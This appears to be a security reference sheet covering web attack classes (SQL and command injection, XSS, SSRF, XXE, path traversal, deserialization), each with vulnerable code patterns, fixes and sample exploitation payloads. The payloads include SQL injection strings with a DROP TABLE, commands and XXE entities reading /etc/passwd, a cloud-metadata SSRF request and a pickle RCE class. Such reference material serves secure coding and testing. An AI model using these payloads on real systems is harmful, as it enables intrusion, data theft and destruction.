# Attack Patterns Reference

## Injection Attacks

### SQL Injection

**Detection patterns:**
```python
# String concatenation in queries
f"SELECT * FROM users WHERE id = {user_id}"
"SELECT * FROM users WHERE id = " + user_id
query = "SELECT * FROM users WHERE id = %s" % user_id
```

**Exploitation:**
```
' OR '1'='1' --           # Auth bypass
' UNION SELECT * FROM users --  # Data extraction
'; DROP TABLE users; --   # Destructive
' AND SLEEP(5) --         # Blind/time-based
```

**Remediation:**
```python
# Parameterized queries
cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))

# ORM (but verify no raw queries)
User.objects.filter(id=user_id)
```

### Command Injection

**Detection patterns:**
```python
os.system(f"ping {host}")
subprocess.call(cmd, shell=True)
eval(user_input)
exec(user_input)
```

**Exploitation:**
```
; id
| cat /etc/passwd
`whoami`
$(whoami)
& dir
```

**Remediation:**
```python
# Use subprocess with list args
subprocess.run(['ping', '-c', '4', host], shell=False)

# Validate input
if not re.match(r'^[\w.-]+$', host):
    raise ValueError("Invalid hostname")
```

### XSS (Cross-Site Scripting)

**Types:**
- Reflected: Input immediately rendered
- Stored: Input saved and rendered later
- DOM-based: Client-side JavaScript manipulation

**Detection patterns:**
```python
# Direct output without encoding
return f"<div>{user_input}</div>"
innerHTML = user_input
document.write(user_input)
```

**Exploitation:**
```html
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
javascript:alert('XSS')
" onfocus="alert('XSS')" autofocus="
```

**Remediation:**
```python
# HTML encoding
from markupsafe import escape
return f"<div>{escape(user_input)}</div>"

# CSP header
Content-Security-Policy: default-src 'self'
```

## Authentication Attacks

### Credential Stuffing
- Use leaked credential databases
- Automated login attempts
- Rate limiting bypass

### Session Hijacking
- Session token theft via XSS
- Session fixation
- Predictable session IDs

### Password Reset Flaws
- Token prediction
- Token reuse
- Host header injection

## Authorization Attacks

### IDOR (Insecure Direct Object Reference)
```
GET /api/users/123/profile  # Your ID
GET /api/users/124/profile  # Someone else's ID (if accessible = IDOR)
```

### Privilege Escalation
- Vertical: User → Admin
- Horizontal: User A → User B's data

### Missing Function Level Access Control
```
# UI hides admin panel but API doesn't check
POST /api/admin/users/delete
```

## Cryptographic Attacks

### Weak Algorithms
- MD5, SHA1 for passwords
- DES, 3DES for encryption
- ECB mode for block ciphers

### Hardcoded Secrets
```python
API_KEY = "sk_live_abc123"  # NEVER
SECRET_KEY = "supersecret"   # NEVER
```

### Insufficient Randomness
```python
import random  # NOT cryptographically secure
random.randint(0, 999999)

# Use instead:
import secrets
secrets.token_hex(32)
```

## Server-Side Attacks

### SSRF (Server-Side Request Forgery)
```
# User controls URL that server fetches
GET /fetch?url=http://internal-server/admin
GET /fetch?url=file:///etc/passwd
GET /fetch?url=http://169.254.169.254/metadata  # Cloud metadata
```

### XXE (XML External Entity)
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>
```

### Path Traversal
```
GET /download?file=../../../etc/passwd
GET /download?file=....//....//etc/passwd
GET /download?file=%2e%2e%2f%2e%2e%2fetc/passwd
```

## Deserialization Attacks

### Python Pickle
```python
import pickle
class RCE:
    def __reduce__(self):
        return (os.system, ('id',))
pickle.dumps(RCE())  # Malicious payload
```

### Java Serialization
- Gadget chains (ysoserial)
- CommonsBeanutils, CommonsCollections

### PHP Object Injection
```php
unserialize($_GET['data']);  # Dangerous
```

## Chaining Vulnerabilities

Common chains:
1. **Info Leak → Auth Bypass**: Leaked credentials
2. **XSS → CSRF → Account Takeover**: Steal session, force actions
3. **SSRF → Internal Access → RCE**: Reach internal services
4. **SQLi → File Read → Config → More SQLi**: Escalate access
5. **Low IDOR → High IDOR → Admin**: Enumerate to admin data
